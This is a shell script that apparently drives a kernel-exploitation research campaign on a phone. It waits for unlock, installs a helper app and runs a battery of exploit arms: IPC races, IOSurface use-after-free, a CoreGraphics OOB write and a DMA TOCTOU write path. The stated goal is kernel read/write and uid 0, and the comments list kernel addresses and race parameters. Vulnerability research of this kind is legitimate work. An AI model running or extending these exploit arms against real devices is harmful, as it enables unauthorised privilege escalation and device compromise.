#!/bin/sh
# Wait for the MiPhone to be unlocked, then launch the helper and run the
# on-device oracle battery (CVE-2026-112507 request-table campaign;
# CVE-2026-112477 IOSurface UAF).
#
# The lock blocks the helper's SSH server: TCP connects but the KEX is reset
# (`kex_exchange_identification: read: Connection reset by peer`).  devicectl's
# error text is *not* a reliable lock signal -- a locked attempt can report the
# 4016 usage-assertion error instead of `Locked` (seen 2026-11-11), and a
# successful launch prints that same 4016 warning.  So the watcher keys on the
# only real signal: the helper answering `id` over SSH.  Every outer round it
# (re)launches the app, then probes SSH for ~45s; on the first successful answer
# it runs the battery and exits.
#
# A previous version launched once, slept a fixed 8s, and fired the battery --
# it lost the 02:03:54 unlock window to a not-yet-listening SSH server.  This
# version does not depend on launch success strings or on a fixed delay.
#
# Usage: lab/watch_unlock_oracle.sh [max_minutes]   (default 120)
set -u
UDID="${SPBY_UDID:?<usage> set SPBY_UDID=<device udid> (no UDID baked into this copy)}"
APP="${SPBY_APP:-com.sptm-lab.SPBYHelper2}"
MIN="${1:-120}"
OUT_DIR="results/krw_probe_2026-11-10e"
LOG="$OUT_DIR/unlock_oracle.log"
mkdir -p "$OUT_DIR"

log() { echo "$(date '+%Y-%m-%d %H:%M:%S') $*" >> "$LOG"; }
# Readiness host. The USB forwarder (`iproxy`) is the primary path, but its link
# can stay stale after the phone reattaches (2026-11-11: the :2224 forwarder kept
# LISTENing while the device was gone, and every probe read as a KEX reset). The
# helper's SSH server is also reachable on the LAN, so if the loopback path never
# answers in a round, discover once and switch. A host is only accepted when the
# helper actually answers `id` (probe_ok), so a foreign :2224 listener cannot win.
HOST="${SPBY_HOST:-127.0.0.1}"
run_cmd() { python3 lab/spby_remote.py --host "$HOST" run "$1" 2>&1; }
probe_ok() {
  # Any non-empty answer that is not one of these transport failures counts as
  # "helper answered".  A hung forwarder surfaces as a *timeout* (not a reset),
  # so the timeout/closed forms must be rejected too -- otherwise a dead link
  # fires the battery and the log records a bogus "oracle complete".
  [ -n "$1" ] && ! printf '%s' "$1" | grep -qiE \
      "reset by peer|kex_exchange|Connection refused|no route|timed out|Connection closed|Operation timed out|Host is down|Permission denied"
}

deadline=$(( $(date +%s) + MIN * 60 ))
log "watcher start (max ${MIN}m; SSH-readiness poll)"

round=1
ready=0
while [ "$(date +%s)" -lt "$deadline" ]; do
  xcrun devicectl device process launch --device "$UDID" --terminate-existing \
      "$APP" -- -startHelper >/dev/null 2>&1
  j=0
  while [ "$j" -lt 15 ]; do
    o="$(run_cmd id)"
    if probe_ok "$o"; then ready=1; break 2; fi
    j=$(( j + 1 ))
    sleep 3
  done
  # Loopback never answered this round: the USB forwarder may be stale even
  # though the phone is fine. Try the LAN path once before burning the round.
  if [ "$ready" -ne 1 ] && [ "$HOST" = "127.0.0.1" ]; then
    lan="$(python3 lab/spby_remote.py discover --timeout 5 2>/dev/null | head -1)"
    if [ -n "$lan" ]; then
      lo="$(python3 lab/spby_remote.py --host "$lan" run id 2>&1)"
      if probe_ok "$lo"; then
        HOST="$lan"; o="$lo"; ready=1
        log "loopback forwarder stale; switched to LAN host $lan"
      fi
    fi
  fi
  if [ "$ready" -eq 1 ]; then break; fi
  if [ $(( round % 3 )) -eq 1 ]; then
    log "round $round: not ready ($(printf '%s' "$o" | head -1))"
  fi
  round=$(( round + 1 ))
  sleep 10
done

if [ "$ready" -ne 1 ]; then
  log "watcher exit: helper never answered after ${MIN}m"
  exit 2
fi
log "helper SSH ready: $(printf '%s' "$o" | head -1)"

# The previously installed build predates the ipc1race burst-cap fix
# (0c3fb03, 00:31 vs build 00:28): on a grown table its `min(..., 32768)`
# clamp kept the burst below headroom, so no round crossed capacity and the
# rescan window the race targets never opened.  Install the freshly built
# bundle before running the battery so the campaign tests current sources.
APP_PATH="${SPBY_APP_PATH:-$HOME/Library/Developer/Xcode/DerivedData/SPBYHelper-hicmplwwalufklayjisriiulvuvu/Build/Products/Debug-iphoneos/VTDraw.app}"
# "Installs current sources" is only true if the bundle was actually rebuilt
# after the last edit.  Seen 2026-11-11: the DerivedData bundle was from 03:32
# while JBApp/ShadingProbe.c had been fixed at 04:39, so the battery would have
# exercised the stale verifier and its false positive.  Compare mtimes and scream.
APP_EXE="$APP_PATH/VTDraw.debug.dylib"
[ -f "$APP_EXE" ] || APP_EXE="$APP_PATH/VTDraw"
if [ -f "$APP_EXE" ]; then
  stale="$(find JBApp -type f \( -name '*.swift' -o -name '*.c' -o -name '*.h' \) \
            -newer "$APP_EXE" 2>/dev/null | head -5)"
  if [ -n "$stale" ]; then
    log "WARNING: bundle is STALE vs sources (battery would test old code):"
    printf '%s\n' "$stale" | while IFS= read -r f; do log "  stale-source: $f"; done
  else
    log "bundle is newer than every JBApp source (current)"
  fi
else
  log "WARNING: no app executable at $APP_EXE; stale-check skipped"
fi
log "installing $APP_PATH"
if xcrun devicectl device install app --device "$UDID" "$APP_PATH" >> "$LOG" 2>&1; then
  log "install ok"
else
  log "install FAILED (battery will run against the installed build)"
fi
xcrun devicectl device process launch --device "$UDID" --terminate-existing \
    "$APP" -- -startHelper >> "$LOG" 2>&1
i=0
ready2=0
while [ "$i" -lt 20 ]; do
  o="$(run_cmd id)"
  if probe_ok "$o"; then ready2=1; break; fi
  i=$(( i + 1 ))
  sleep 3
done
log "post-install SSH ready=$ready2"

{
  echo "==== oracle run $(date '+%Y-%m-%d %H:%M:%S') ===="
  echo "--- id ---"
  run_cmd "id"
  echo "--- uname ---"
  run_cmd "uname"
  echo "--- portcount ---"
  run_cmd "portcount"
  # uid0 is instantaneous and is the standing-verdict check, so it runs before
  # any panic-prone race arm — a panic later in the battery must not cost it.
  echo "--- uid0 (stage-C/D, expected errNoKernelPrimitive) ---"
  run_cmd "uid0"
  echo "--- ipc1race 20 4 (CVE-2026-112507 request-table campaign) ---"
  run_cmd "ipc1race 20 4"
  # `ave ntl-exact` (`ntlExactSetterReadback`) is `ave ntl` plus a
  # VTSessionCopyProperty readback of NumberOfTemporalLayers, over the same
  # session-per-rung lifecycle and the same below-threshold values [1,7,13,15]
  # that the safe `ave ntl` ladder already ran on-device without panic.
  echo "--- ave ntl-exact (AVE NTL exact bridged-Int setter + CopyProperty readback; no panic-band value) ---"
  run_cmd "ave ntl-exact"
  # The two CVE-2026-84495 lifetime probes target the only two 24A446 functions
  # that survived the static candidate matrix as `plausible`
  # (H1 `_ipc_port_dnnotify` [0xfffffff00a215e24,0xfffffff00a215f18),
  #  H2 `IOSKMapper::free`   [0xfffffff00aa064c4,0xfffffff00aa065fc)).
  # Their oracle is a *kernel panic*, not a return code: a hit reboots the phone
  # and drops a `.ips` that `lab/classify_84495_crash.py` maps into a candidate
  # range. A clean `survived=yes` is a negative, not proof the bug is absent.
  echo "--- dnnotify 20 4 (CVE-2026-84495 H1 ipc_port_dnnotify request-table walk) ---"
  run_cmd "dnnotify 20 4"
  echo "--- iokmap 20 4 (CVE-2026-84495 H2 IOSKMapper::free teardown race) ---"
  run_cmd "iokmap 20 4"
  # The 112611 arm runs the CoreGraphics Type-5 OOB-write chain end to end and is
  # the in-situ test for the fake-page verifier fix (commit 4bf69e1): it must now
  # report bytes_changed=0 unless CG actually wrote the page. Single-shot and it
  # can fault the helper process, so it comes before the two 112477 arms below.
  echo "--- 112611 (CG Type-5 OOB write -> fake-page callback; verifier-FP fix in situ) ---"
  run_cmd "112611"
  # `race noCopyDrain` is the repo's only *designed* kernel-write path: a DART/GPU
  # stale-mapping TOCTOU (§4C formation) whose §4D milestone is a structural page
  # (`structured>0`) and whose §4E step fires a DMA write. The 112611 arm above
  # only reaches cmdRace if the CG callback fires (got_exec), which it does not on
  # the standing build — so without this arm the battery never exercises the write
  # path directly. Parameters are the documented H1 config (docs/NEXT_DEVICE_SESSION.md),
  # not yet run at this width; `structured=0` is the expected negative.
  echo "--- race 8 2 noCopyDrain 16 384 (§4C/§4D/§4E designed DMA TOCTOU write path) ---"
  run_cmd "race 8 2 noCopyDrain 16 384"
  # H2/H3 are the other documented §4B reclaim primitives with the *same* §4D
  # oracle (`structured>0`): IOSurface pressure purge (H2) and the wired-surface
  # maphold reclaim (H3) (docs/NEXT_DEVICE_SESSION.md). Both showed the reclaim
  # prerequisite on device (`purged=1` / `RECLAIMED`) but only at 1x1 width, so
  # the wider campaign is new evidence; a reclaim without a structured page is
  # still `structured=0`/`§4E: no hits yet` and reads NEGATIVE. Kept with the
  # write path, above the closed-path 112477 arms.
  echo "--- race 6 2 pressureios (H2 IOSurface pressure purge + stale AGX read) ---"
  run_cmd "race 6 2 pressureios"
  echo "--- race 6 2 maphold (H3 wired-surface reclaim + spray) ---"
  run_cmd "race 6 2 maphold"
  # Independent end-state check for the objective ("did we obtain a kern rw /
  # uid 0?"). The `uid0` arm above runs *before* any attack arm; this one runs
  # after every kern-write-shaped arm and before the panic-prone closed-path
  # arms, so an elevation produced by any of them is caught even if that arm's
  # own report was truncated. Reads INFO (uid=501) when clean, HIT on uid=0.
  echo "--- id (post-kern-write-arms: independent end-state uid check) ---"
  run_cmd "id"
  # --- closed-path arms, deliberately last -------------------------------------
  # CVE-2026-112477 is settled as a deterministic kernel-panic invariant, not an
  # R/W primitive: results/iosurface_notify_lifetime_verdict_2026-11-10.md shows
  # teardown never purges root+0x188, the later walk is guaranteed, and both
  # callback sinks are PAC-hardened (autda/xpacd against the slot address) or
  # write a non-attacker per-CPU token. That document's own instruction is not to
  # spend device reboots on it. It is kept only because the arms were already in
  # the campaign, and moved behind every arm that can still produce a new fact:
  # a panic here (which is the expected outcome) now costs nothing above.
  echo "--- iosclirace secs=12 churn=2 storm=4 sel17=24 (CVE-2026-112477; closed DoS) ---"
  run_cmd "iosclirace secs=12 churn=2 storm=4 sel17=24"
  echo "--- iosclirace secs=8 churn=2 storm=2 double (112477 late-gate double close; closed DoS) ---"
  run_cmd "iosclirace secs=8 churn=2 storm=2 double"
} >> "$LOG" 2>&1

# Reduce the run to per-arm labels. Only a HIT line may be cited as a primitive;
# a missing arm means the battery was truncated (panic or dead link). Reading the
# log happens before the appended output, so this is safe with the same path.
echo "==== battery verdict $(date '+%Y-%m-%d %H:%M:%S') ====" >> "$LOG"
python3 lab/battery_verdict.py "$LOG" >> "$LOG" 2>&1 || true

log "oracle complete; see $LOG"
exit 0
